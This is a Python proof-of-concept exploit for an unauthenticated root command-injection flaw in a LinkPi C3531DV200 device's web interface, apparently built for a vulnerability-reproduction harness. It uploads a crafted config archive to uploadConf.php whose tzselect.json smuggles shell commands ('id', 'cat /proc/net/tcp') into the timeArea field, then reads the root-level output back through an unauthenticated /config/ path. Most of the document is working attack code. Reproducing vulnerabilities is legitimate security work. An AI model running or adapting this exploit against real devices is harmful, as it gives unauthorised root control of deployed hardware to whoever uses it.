#!/usr/bin/env python3
"""VULN-uploadconf-tzselect-rce - LinkPi C3531DV200 web UI unauthenticated command
injection (root) via config archive upload /link/webflex/link/upd/uploadConf.php.

/link/webflex/link/upd/uploadConf.php includes no session.php and performs no
authentication. It saves the uploaded file to /link/update/configs.zip and runs

    exec("unzip -o /link/update/configs.zip -d /link/config/");
    if(file_exists("/link/config/misc/timezone/tzselect.json")) {
        $tzselect = json_decode(file_get_contents(...), true);
        $area = $tzselect["timeArea"]; $city = $tzselect["timeCity"];
        exec("cp /link/config/misc/timezone/zoneinfo/".$area."/".$city." /etc/localtime");
    }

The archive is attacker-controlled, so the attacker supplies tzselect.json with
shell metacharacters in timeArea/timeCity -> root command execution (php-fpm is
started with -R, user=root). Output is written to /link/config/ and read back
through the unauthenticated /config/ nginx alias.

Steps (all through the nginx front-end, port 80):
  1. control: GET /dashboard.php            -> 302 /login.php (session gate exists)
  2. control: GET /config/rce_conf.txt      -> 404 (absent before trigger)
  3. trigger: multipart POST /link/upd/uploadConf.php with configs.zip containing
       misc/timezone/tzselect.json = {"timeArea":"x; id > /link/config/rce_conf.txt; #","timeCity":"y"}
     -> {"isSuccess":true}
  4. readback: GET /config/rce_conf.txt     -> uid=0(root) gid=0(root) groups=0(root)
  5. source check: a second archive whose timeArea writes /proc/net/tcp to
     /link/config/rce_src.txt; the ESTABLISHED connection to :80 shows the
     Docker host forwarding address (non-loopback inside the container).

Hard contract (repro-verify.sh):
  - last line: REPRO_VERDICT: PASS|FAIL|UNVERIFIED <evidence>
  - exit 0 PASS / 1 FAIL / 4 UNVERIFIED
  - REPRO_NONCE is sent as X-Repro-Nonce on every request (found in the PCAP)
"""
import argparse
import io
import json
import os
import re
import sys
import time
import traceback
import urllib.error
import urllib.request
import uuid
import zipfile


def nonce():
    return os.environ.get("REPRO_NONCE", "").strip()


class _NoRedirect(urllib.request.HTTPRedirectHandler):
    def redirect_request(self, req, fp, code, msg, headers, newurl):
        return None


def http_request(url, method="GET", headers=None, data=None, timeout=20):
    opener = urllib.request.build_opener(urllib.request.ProxyHandler({}), _NoRedirect())
    req = urllib.request.Request(url, method=method, data=data)
    for k, v in (headers or {}).items():
        req.add_header(k, v)
    if nonce() and not any(k.lower() == "x-repro-nonce" for k in (headers or {})):
        req.add_header("X-Repro-Nonce", nonce())
    try:
        with opener.open(req, timeout=timeout) as resp:
            return resp.status, dict(resp.headers), resp.read().decode("utf-8", "replace")
    except urllib.error.HTTPError as e:
        try:
            body = e.read().decode("utf-8", "replace")
        except Exception:
            body = ""
        return e.code, dict(e.headers or {}), body
    except Exception as e:
        return 0, {}, "<request failed: %s>" % e


def multipart(fields, files):
    boundary = "----vuln" + uuid.uuid4().hex
    out = []
    for name, value in fields:
        out.append(("--" + boundary).encode())
        out.append(('Content-Disposition: form-data; name="%s"' % name).encode())
        out.append(b"")
        out.append(str(value).encode())
    for name, filename, content, ctype in files:
        out.append(("--" + boundary).encode())
        out.append(('Content-Disposition: form-data; name="%s"; filename="%s"' % (name, filename)).encode())
        out.append(("Content-Type: %s" % ctype).encode())
        out.append(b"")
        out.append(content)
    out.append(("--" + boundary + "--").encode())
    out.append(b"")
    return b"\r\n".join(out), "multipart/form-data; boundary=" + boundary


def make_configs_zip(time_area_cmd):
    buf = io.BytesIO()
    with zipfile.ZipFile(buf, "w", zipfile.ZIP_DEFLATED) as z:
        tz = {"timeArea": time_area_cmd, "timeCity": "y"}
        z.writestr("misc/timezone/tzselect.json", json.dumps(tz))
    return buf.getvalue()


class Checks:
    def __init__(self):
        self.items = []

    def add(self, name, ok, evidence=""):
        ok = bool(ok)
        self.items.append({"name": name, "ok": ok, "evidence": str(evidence)[:400]})
        print(("[PASS] " if ok else "[FAIL] ") + name + (": " + str(evidence)[:400] if evidence else ""))
        return ok

    @property
    def all_ok(self):
        return bool(self.items) and all(i["ok"] for i in self.items)


def finish(verdict, evidence, code=None):
    verdict = verdict if verdict in ("PASS", "FAIL", "UNVERIFIED") else "UNVERIFIED"
    evidence = str(evidence).replace("\n", " ").strip()
    if verdict == "PASS" and not evidence:
        verdict, evidence = "FAIL", "PASS missing evidence text"
    # Give dumpcap time to flush the last packets to disk before the verifier stops
    # and archives the pcap (on macOS the capture helper cannot signal dumpcap; the
    # archive copy otherwise races the last response/readback frames).
    time.sleep(0.8)
    print("REPRO_VERDICT: %s %s" % (verdict, evidence))
    if code is None:
        code = 0 if verdict == "PASS" else (4 if verdict == "UNVERIFIED" else 1)
    sys.exit(code)


def decode_proc_addr(addr):
    ip_hex, port_hex = addr.split(":")
    raw = bytes.fromhex(ip_hex)
    return ".".join(str(b) for b in raw[::-1]), int(port_hex, 16)


def parse_established_clients(proc_tcp_text, local_port=80):
    out = []
    for line in proc_tcp_text.splitlines():
        f = line.split()
        if len(f) < 4 or not re.fullmatch(r"\d+:", f[0]):
            continue
        try:
            lip, lport = decode_proc_addr(f[1])
            rip, rport = decode_proc_addr(f[2])
        except Exception:
            continue
        if f[3] == "01" and lport == local_port:
            out.append((lip, lport, rip, rport))
    return out


def upload_conf(base, zip_bytes):
    body, ctype = multipart([], [("file", "configs.zip", zip_bytes, "application/zip")])
    return http_request(base + "/link/upd/uploadConf.php", method="POST",
                        headers={"Content-Type": ctype}, data=body)


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--target", required=True, help="host or http://host:port")
    ap.add_argument("--port", type=int, default=None)
    ap.add_argument("--json", action="store_true")
    args = ap.parse_args()

    host, port = args.target, args.port
    if port is None and args.target.count(":") == 1 and not args.target.startswith("http"):
        host, p = args.target.rsplit(":", 1)
        port = int(p)
    if args.target.startswith("http"):
        rest = args.target.split("://", 1)[1].rstrip("/")
        if ":" in rest and port is None:
            host, p = rest.rsplit(":", 1)
            port = int(p)
        elif port is None:
            host = rest
            port = 80
        else:
            host = rest.split(":")[0]
    base = "http://%s:%d" % (host, port)
    print("target=%s port=%s nonce=%s" % (host, port, nonce() or "<unset>"))

    checks = Checks()
    evidence_parts = []

    # 1. control: normal UI page is gated by link/session.php
    st, hdrs, body = http_request(base + "/dashboard.php")
    loc = hdrs.get("Location") or hdrs.get("location") or ""
    checks.add("control: GET /dashboard.php redirects to login (session gate exists)",
               st in (301, 302, 303, 307) and "login.php" in loc,
               "HTTP %s Location=%r" % (st, loc))

    # 2. control: readback file absent before trigger
    st, hdrs, body = http_request(base + "/config/rce_conf.txt")
    checks.add("control: GET /config/rce_conf.txt is 404 before trigger", st == 404, "HTTP %s" % st)

    # 3. trigger: unauthenticated config archive upload with tzselect injection
    st, hdrs, body = upload_conf(base, make_configs_zip("x; id > /link/config/rce_conf.txt; #"))
    ok_upload = False
    try:
        ok_upload = json.loads(body).get("isSuccess") is True
    except Exception:
        pass
    checks.add("trigger: POST /link/upd/uploadConf.php unauthenticated archive upload accepted",
               st == 200 and ok_upload, "HTTP %s body=%r" % (st, body.strip()[:120]))

    # 4. readback via unauthenticated /config/ alias
    st, hdrs, body = http_request(base + "/config/rce_conf.txt")
    m = re.search(r"uid=0\(root\)\s+gid=0\(root\)", body)
    checks.add("readback: GET /config/rce_conf.txt shows command output as root",
               st == 200 and bool(m), "HTTP %s body=%r" % (st, body.strip()[:120]))
    if m:
        evidence_parts.append("GET /config/rce_conf.txt -> %r" % body.strip()[:80])

    # 5. source address evidence inside the container: /proc/net/tcp
    st, hdrs, body = upload_conf(base, make_configs_zip("x; cat /proc/net/tcp > /link/config/rce_src.txt; #"))
    st2, hdrs2, proc_tcp = http_request(base + "/config/rce_src.txt")
    conns = parse_established_clients(proc_tcp, 80) if st2 == 200 else []
    non_loop = [c for c in conns if c[2] not in ("127.0.0.1", "0.0.0.0")]
    checks.add("source: request arrives from non-loopback client (container /proc/net/tcp)",
               st == 200 and st2 == 200 and bool(non_loop),
               "HTTP %s/%s established on :80 -> %r" % (st, st2, conns[:4]))
    if non_loop:
        evidence_parts.append("container-side source %s" % non_loop[0][2])

    if args.json:
        print(json.dumps({"checks": checks.items}, ensure_ascii=False, indent=2))

    if checks.all_ok:
        finish("PASS", "; ".join(evidence_parts) or "root command execution via uploadConf tzselect")
    else:
        failed = [i["name"] for i in checks.items if not i["ok"]]
        finish("FAIL", "failed checks: " + "; ".join(failed))


if __name__ == "__main__":
    try:
        main()
    except SystemExit:
        raise
    except Exception as e:
        traceback.print_exc()
        finish("FAIL", "PoC exception: %s: %s" % (type(e).__name__, e))
